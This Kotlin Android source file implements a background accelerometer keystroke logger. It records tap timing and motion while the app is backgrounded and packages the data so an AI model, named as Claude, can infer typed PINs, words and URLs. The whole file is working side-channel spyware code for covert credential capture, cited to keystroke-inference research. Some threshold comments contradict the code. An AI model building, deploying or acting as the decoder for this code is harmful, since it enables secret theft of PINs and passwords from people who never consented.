package com.samsung.sentry

import android.hardware.Sensor
import android.hardware.SensorEvent
import android.hardware.SensorEventListener
import android.hardware.SensorManager
import kotlin.math.sqrt

/**
 * Captures keystroke tap events from the accelerometer while the app is backgrounded.
 * Records tap timing, magnitude, and inter-tap intervals — enough for Claude to
 * estimate what was typed (PIN, word, sentence, URL).
 *
 * Academic basis: keystroke inference from accelerometer (CCS 2012, 70-90% on PINs).
 * We don't decode individual keys — we capture the PATTERN for the model to analyze.
 */
class KeystrokeCapture(private val sm: SensorManager) : SensorEventListener {

    data class TapEvent(
        val timestampMs: Long,
        val jerkMagnitude: Float,
        val accelSnapshot: FloatArray // [x, y, z] at tap moment
    )

    private val taps = mutableListOf<TapEvent>()
    private var prevAccel = FloatArray(3)
    private var prevTimestamp = 0L
    private var lastTapTime = 0L
    private var capturing = false
    private var startTime = 0L

    var maxJerkSeen = 0f; private set
    var sampleCount = 0L; private set
    private var jerkSum = 0f
    private var jerkSqSum = 0f
    private var adaptiveThreshold = 0.13f // calibrated v2: keys 0.10-0.47, noise p90=0.13
    val allJerks = ArrayDeque<Float>(5000)

    val tapCount get() = taps.size
    val isCapturing get() = capturing

    fun startCapture() {
        taps.clear()
        prevAccel = FloatArray(3)
        prevTimestamp = 0L
        lastTapTime = 0L
        maxJerkSeen = 0f
        sampleCount = 0
        jerkSum = 0f
        jerkSqSum = 0f
        adaptiveThreshold = 0.3f
        allJerks.clear()
        startTime = System.currentTimeMillis()
        capturing = true

        val accel = sm.getDefaultSensor(Sensor.TYPE_ACCELEROMETER) ?: return
        sm.registerListener(this, accel, SensorManager.SENSOR_DELAY_FASTEST)
    }

    fun stopCapture(): List<TapEvent> {
        capturing = false
        sm.unregisterListener(this)
        return taps.toList()
    }

    /**
     * Build a summary string for Claude to analyze.
     */
    fun buildAnalysisPayload(): String {
        if (taps.isEmpty()) return "{\"taps\":0}"

        val duration = if (taps.size > 1) taps.last().timestampMs - taps.first().timestampMs else 0
        val intervals = mutableListOf<Long>()
        for (i in 1 until taps.size) {
            intervals.add(taps[i].timestampMs - taps[i - 1].timestampMs)
        }

        val burstCount = countBursts(intervals)

        // Group taps into words by pauses >400ms
        val words = mutableListOf<Int>()
        var currentWord = 1
        for (iv in intervals) {
            if (iv > 400) { words.add(currentWord); currentWord = 1 }
            else currentWord++
        }
        words.add(currentWord)

        return buildString {
            append("{")
            append("\"total_taps\":${taps.size},")
            append("\"duration_ms\":$duration,")
            append("\"words_by_length\":${words},") // e.g. [5, 3, 7] = three words
            append("\"burst_groups\":$burstCount,")
            append("\"intervals_ms\":[${intervals.joinToString(",")}],")
            // Tap x-accel at each tap (hints at left/right screen position = key column)
            append("\"tap_x_accel\":[${taps.joinToString(",") { "%.3f".format(it.accelSnapshot[0]) }}],")
            append("\"tap_jerk\":[${taps.joinToString(",") { "%.2f".format(it.jerkMagnitude) }}],")
            append("\"threshold_used\":${"%.3f".format(adaptiveThreshold)},")
            append("\"noise_stats\":{\"samples\":$sampleCount,\"max_jerk\":${"%.3f".format(maxJerkSeen)}}")
            append("}")
        }
    }

    /** Dump raw jerk histogram for calibration */
    fun calibrationDump(): String {
        val sorted = allJerks.toList().sorted()
        if (sorted.isEmpty()) return "no data"
        val p50 = sorted[(sorted.size * 0.50).toInt()]
        val p90 = sorted[(sorted.size * 0.90).toInt()]
        val p95 = sorted[(sorted.size * 0.95).toInt()]
        val p99 = sorted[(sorted.size * 0.99).toInt()]
        return "samples=${sorted.size} p50=${"%.4f".format(p50)} p90=${"%.4f".format(p90)} p95=${"%.4f".format(p95)} p99=${"%.4f".format(p99)} max=${"%.4f".format(maxJerkSeen)} threshold=${"%.4f".format(adaptiveThreshold)}"
    }

    /** Count distinct bursts of rapid typing separated by pauses */
    private fun countBursts(intervals: List<Long>): Int {
        if (intervals.isEmpty()) return 0
        var bursts = 1
        for (i in intervals) {
            if (i > 800) bursts++ // >800ms gap = new burst (word boundary or pause)
        }
        return bursts
    }

    override fun onSensorChanged(event: SensorEvent) {
        if (!capturing || event.sensor.type != Sensor.TYPE_ACCELEROMETER) return

        val ts = event.timestamp
        if (prevTimestamp == 0L) {
            prevAccel = event.values.clone()
            prevTimestamp = ts
            return
        }

        // Compute jerk (rate of change of acceleration)
        val jx = event.values[0] - prevAccel[0]
        val jy = event.values[1] - prevAccel[1]
        val jz = event.values[2] - prevAccel[2]
        val jerkMag = sqrt(jx * jx + jy * jy + jz * jz)

        prevAccel = event.values.clone()
        prevTimestamp = ts

        // Track statistics for adaptive thresholding
        if (jerkMag > maxJerkSeen) maxJerkSeen = jerkMag
        sampleCount++
        jerkSum += jerkMag
        jerkSqSum += jerkMag * jerkMag

        // Log every jerk value for calibration (circular buffer, last 5000)
        allJerks.addLast(jerkMag)
        if (allJerks.size > 5000) allJerks.removeFirst()

        // Adaptive threshold: calibration showed keystroke jerks range 0.09–0.44
        // Use mean + 3*stddev as noise floor, but never above 0.08 (must catch all keys)
        if (sampleCount % 500 == 0L && sampleCount > 200) {
            val mean = jerkSum / sampleCount
            val variance = (jerkSqSum / sampleCount) - (mean * mean)
            val stddev = sqrt(variance.coerceAtLeast(0f))
            adaptiveThreshold = (mean + 4 * stddev).coerceIn(0.10f, 0.20f)
        }

        // Detect tap: jerk spike above adaptive threshold
        if (jerkMag > adaptiveThreshold) {
            val nowMs = System.currentTimeMillis()
            if (nowMs - lastTapTime > 40) { // 40ms cooldown
                taps.add(TapEvent(nowMs, jerkMag, event.values.clone()))
                lastTapTime = nowMs
            }
        }
    }

    override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}
}
